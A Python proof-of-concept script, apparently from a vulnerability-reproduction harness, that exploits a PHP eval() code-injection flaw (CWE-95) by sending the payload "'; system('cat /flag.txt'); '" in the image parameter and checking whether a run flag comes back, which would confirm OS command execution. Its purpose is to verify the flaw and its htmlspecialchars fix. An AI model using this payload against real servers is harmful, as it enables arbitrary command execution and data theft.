"""Variant (class: PHP code injection via eval(), CWE-95/94) - command execution.

Same sink and entry point as the PoC, but instead of concatenating a file read the payload closes
the echo statement and calls ``system('cat /flag.txt')``, then re-opens a harmless string literal so
the evaluated source stays syntactically valid. It shows the injection yields full operating-system
command execution in the server process, not only file reading; the reference fix (echo the value
with ``htmlspecialchars`` instead of ``eval``) blocks it.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# eval sees: echo '<img src="'; system('cat /flag.txt'); '">';
PAYLOAD = "'; system('cat /flag.txt'); '"

url = base + "/index.php?image=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
